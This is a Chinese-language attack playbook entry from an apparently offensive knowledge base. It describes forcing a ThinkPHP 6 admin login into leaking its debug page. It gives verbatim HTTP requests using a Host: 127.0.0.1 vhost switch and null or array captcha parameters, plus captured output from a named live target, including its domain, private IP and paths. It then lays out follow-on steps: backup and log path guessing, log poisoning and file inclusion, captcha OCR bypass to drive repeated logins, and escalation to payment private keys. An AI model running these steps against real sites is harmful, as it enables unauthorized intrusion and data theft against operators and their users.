# ThinkPHP 6 后台 APP_DEBUG 误开 → 未认证 500 调试页泄露绝对路径 / 内网地址 / 框架版本 / 完整调用栈

## 一句话
ThinkPHP 6 的调试异常页（`<title>系统发生错误</title>`）在生产环境被误开时，只要构造一个让控制器把 **null 或 array** 传给强类型形参的请求，框架就会把未捕获异常渲染成完整调试页返回给未认证者：docroot 绝对路径、vendor/app 源码文件与行号、完整调用栈、全部 POST 变量与 Server 环境变量（私网 IP、内网服务名、nginx 版本），页脚还带 ThinkPHP 精确小版本。

与「数组参数打业务 API」（kb id 587）不同：那条走的是 TP5 自研 JSON API 把错误文案塞进 `msg`；本条是 **ThinkPHP 6 后台应用**在 `APP_DEBUG=true` 下吐 HTML 调试页，泄露面大一个量级（整段 Environment Variables + 调用栈）。

## 前置条件
- 目标是 **ThinkPHP 6**（本例 6.0.12LTS），`.env` 中 `APP_DEBUG=true` 且漏到生产；
- 后台是多应用结构，登录 action 位于 `app\admin\controller\Login`，挂在 `/admin` 前缀；
- 该 action 内部会调 `think\captcha\Captcha::check(string $ckey, string $code)`（或其它强类型形参），且**没有前置类型校验/判空**；
- 能选到该后台 vhost。若前置 nginx 按 Host 选路，把 `Host` 改成 `127.0.0.1` 即可落到同 IP 默认 vhost（完整手法见 kb id 933）；
- 无需账号 / Cookie / 验证码。

## 请求（实测原样）

### Step0 证明落在了 ACC 后台 vhost，而不是主站
```http
GET /admin/Login/index.html HTTP/1.1
Host: 127.0.0.1
User-Agent: <ARTEX_UA>
Accept: text/html,*/*
```
→ `HTTP/1.1 200 OK`，3650B，`<title>ACC</title>`，页面 JS 里 `base_url = '/admin'`、`axios('/admin/Login/verify.html')`、`axios.post('/admin/Login/index.html', ...)`。
（若返回主站首页或 404，说明没选到该 vhost，先解决选路。）

可选：先取验证码，为 Step1-B 与后续登录面测试准备会话
```http
GET /admin/Login/verify.html HTTP/1.1
Host: 127.0.0.1
```
→ `HTTP/1.1 200`，`content-type: application/json`，`Set-Cookie: PHPSESSID=...; server_session_...=...`，
body `{"data":{"key":"6af48402c1569","img":"data:image/png;base64,..."},"verify_status":true,"status":200}`。
`data.key` 随会话有效，数组化触发时用作 `key=`。

### Step1-A 触发调试页 —— 关键是**不带 verify/key**（null → Argument 1）
```http
POST /admin/Login/index.html HTTP/1.1
Host: 127.0.0.1
User-Agent: <ARTEX_UA>
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

username=t3stusr9x&password=Plz9x2Qq&rememberMe=true
```
（普通 form 承载亦可，TE:chunked 非必需。）

→ `HTTP/1.1 500`，`Content-Length: 28666`，`<title>系统发生错误</title>`

关键回显（本靶标实测值，仅作样本，不要当成通用常量）：
```
[0] TypeError in /www/wwwroot/dapp.acccoin.vip/vendor/topthink/think-captcha/src/Captcha.php line 142
    Argument 1 passed to think\captcha\Captcha::check() must be of the type string, null given
...  app\admin\controller\Login->index()   [Login.php line 26]

Environment Variables:
  DOCUMENT_ROOT  = /www/wwwroot/dapp.acccoin.vip/public
  SERVER_NAME    = accldkjdfweodapp.acccoin.vip
  SERVER_ADDR    = 172.26.170.194
  SERVER_SOFTWARE= nginx/1.26.1
  DOCUMENT_URI   = /index.php
  QUERY_STRING   = s=/admin/Login/index.html

ThinkPHP V6.0.12LTS
```

### Step1-B 变体：verify 传数组（array → Argument 2），同页泄露 + 回显 vendor 源码行
```http
POST /admin/Login/index.html HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<上一步会话>

username=probe0001&password=Probe0001x&verify[]=x&key=6af48402c1569&rememberMe=true
```
→ `HTTP/1.1 500`，`<title>系统发生错误</title>`
```
Argument 2 passed to think\captcha\Captcha::check() must be of the type string, array given
TypeError in /www/wwwroot/dapp.acccoin.vip/vendor/topthink/think-captcha/src/Captcha.php line 142
  （调试页同时渲染 lines 132-151，即 check(string $ckey, string $code) 的实现与 cache store 用法）
at captcha_check() in /www/wwwroot/dapp.acccoin.vip/app/admin/controller/Login.php line 26
SERVER_NAME=accldkjdfweodapp.acccoin.vip / SERVER_ADDR=172.26.170.194
DOCUMENT_ROOT=/www/wwwroot/dapp.acccoin.vip/public / SERVER_SOFTWARE=nginx/1.26.1
```
价值：数组化那一路会额外渲染 vendor 方法体（源码片段），比 null 那一路多漏实现细节；也直接证明形参是两个 string。

### Step2 反向确认：验证码通道可用（不是死接口）
带正确验证码 POST 同一接口：
```http
POST /admin/Login/index.html HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<同会话>

username=probe0001&password[]=Probe0001x&verify=<OCR识别值>&key=<data.key>&rememberMe=true
```
→ `HTTP/1.1 200`，53B：`{"status":411,"msg":"请检查用户名或者密码"}`
说明已过验证码校验、进入口令分支，接口可被反复驱动做登录逻辑测试（验证码识别见 kb id 1145）。

## 判据（三条同时成立）
1. **HTTP 500 + 调试页特征**：正文 `<title>系统发生错误</title>`，页脚有 `ThinkPHP Vx.y.z`；
2. **源码坐标**：`vendor/…/Xxx.php line N`（vendor 绝对路径）+ `app\<模块>\controller\<类>-><方法>()  <文件>.php line N`；
3. **环境变量段**：`DOCUMENT_ROOT` 为绝对路径、`SERVER_ADDR` 为私网地址、`SERVER_NAME` 为内网/默认真实服务名。

只出现 1 而没有 2、3（例如 `Whoops` / 友好错误页 / 泛化 500），说明 `APP_DEBUG=false` 或框架把异常收敛，判否。

补充判据（很有用）：调用栈里直接出现 `app\admin\controller\Login->index()`，说明该 action **没有被前置 ACL 拦下**，请求真进了控制器——这是「后台登录 action 无前置鉴权」的间接证据。对比 kb id 933 Step6（dashboard 仍跳登录页）可确定：登录前的 action 可达，登录态之后仍受保护。

## 两种触发与「为什么必须异常化」
控制器写法大致是：

```php
$ckey = $this->request->post('key');
$code = $this->request->post('verify');   // 缺参 → null；verify[]=x → array
if (!captcha_check($ckey, $code)) { ... }
```

`Captcha::check()` 的形参声明为 `string`，PHP 7.x 下：
- 不带 `verify`（或 `key`）→ `Argument 1 ... null given`；
- `verify[]=x` → `Argument 2 ... array given`。

两者都会抛未捕获 `TypeError` → 调试页。而带上了 `verify`/`key` 但值错误时，走的是「验证码错误」业务分支，**只返回业务 JSON，不会出调试页**。所以：

- 想要调试页 → 故意不带 `verify`、`key`，或把 `verify` 数组化；
- 想做验证码凭据强度验证 → 才需要正常带 `verify`+`key`（见 kb id 1145）。

## 拿到之后怎么用
- **docroot 绝对路径** → 猜 `/runtime/log/`、`/runtime/session/`、`/backup/*.sql.gz`、`/public/uploads/`、`*.tar.gz`，以及写入型链路（日志投毒 / 模板落盘）的落地目录。
- **内网服务名 `SERVER_NAME`** → 内部 DNS/同机兄弟 vhost 寻址；与 `SERVER_ADDR` 私网 IP 组合，可判断该应用在 DMZ 的哪一段、是否与其它业务同机。
- **ThinkPHP 精确版本** → 决定下一步试哪类链：6.0.x 的多语言 include、session 文件包含、`think\captcha`、`APP_DEBUG` 栈里的可控参数等。**版本号只用于收窄范围，别拿它直接咬 CVE，必须再验证。**
- **调试页渲染的 vendor 源码行** → 直接得到验证码校验的形参名、缓存 store 用法，用于构造「验证码复用/会话绑定」类测试。
- **调用栈行号** → 判断控制器方法边界与前置校验位置；配合「行号是否随参数推进」可做形参名 oracle（思路参见 kb id 331）。
- 调试页会回显**全部 POST 变量**：这也是判断表单字段名/后端取值方式的白盒级信息，但同时也是风险——见下。

## 失败原因（假阴性/假阳性）
1. **带上了合法的 verify/key** → 走业务分支，200 + `{"status":411,...}`，没有调试页。删掉或改数组再打。
2. **APP_DEBUG=false** → 500 但只有泛化页/友好页，无 vendor 路径、无 Environment Variables。判否，别继续在这一层耗。
3. **没选到后台 vhost** → 405/404/主站页；先按 kb id 933 用 `Host: 127.0.0.1`（或 `X-Forwarded-Host: 127.0.0.1`）确认 `base_url='/admin'`。
4. **HTTP/2 改 Host** 被对端 `PROTOCOL_ERROR` → 加 `--http1.1`；本机有 HTTP 代理时这类目标常出现 `SSL unexpected eof`，要么 `--noproxy '*'`，要么固定出口。
5. **数组化但 key 与会话不匹配** → 可能先命中「验证码错误」业务分支，先把 GET verify.html 的 Set-Cookie 与 data.key 配对使用。
6. **路径双斜杠** `/admin//Login/index.html` 也能进（部分目标对路径归一化宽松），但路由匹配/参数解析可能不同，先试单斜杠标准路径。
7. **调试页体积巨大（~28KB）** → 别用 `head -c 200` 就判否，必须 `-o file` 落盘后 grep `DOCUMENT_ROOT` / `ThinkPHP V`。

## 边界与定级
单条只泄露路径/版本/内网地址/源码组织，不含业务数据、不含凭据 → **medium**（比 kb id 587 的 low 高一档，因为泄露整段环境变量与调用栈，可直接支撑后续落盘/包含/内部寻址）。数组化变体额外泄露 vendor 方法体，但定级不变。
若调试页的 Environment Variables 里出现数据库口令、第三方 AppSecret、私钥等 → 直接升 critical，并转入对应验活条目（如 kb id 726 的支付私钥验活思路）。

## 相邻条目（同靶标，别重复造）
- kb id 933：Host/X-Forwarded-Host 选路到默认 vhost，拿后台登录页与验证码接口（本条的前置）。
- kb id 587：主站 TP5 JSON API 数组参数 → `msg` 里回显路径/类名/行号（不同应用、不同版本）。
- kb id 1145：同后台 4 位验证码 ddddocr 绕过（需要正常带 verify/key，与本条互补）。
- kb id 1309：同后台登录的键值/类型注入阴性结论 + application/json 承载可用。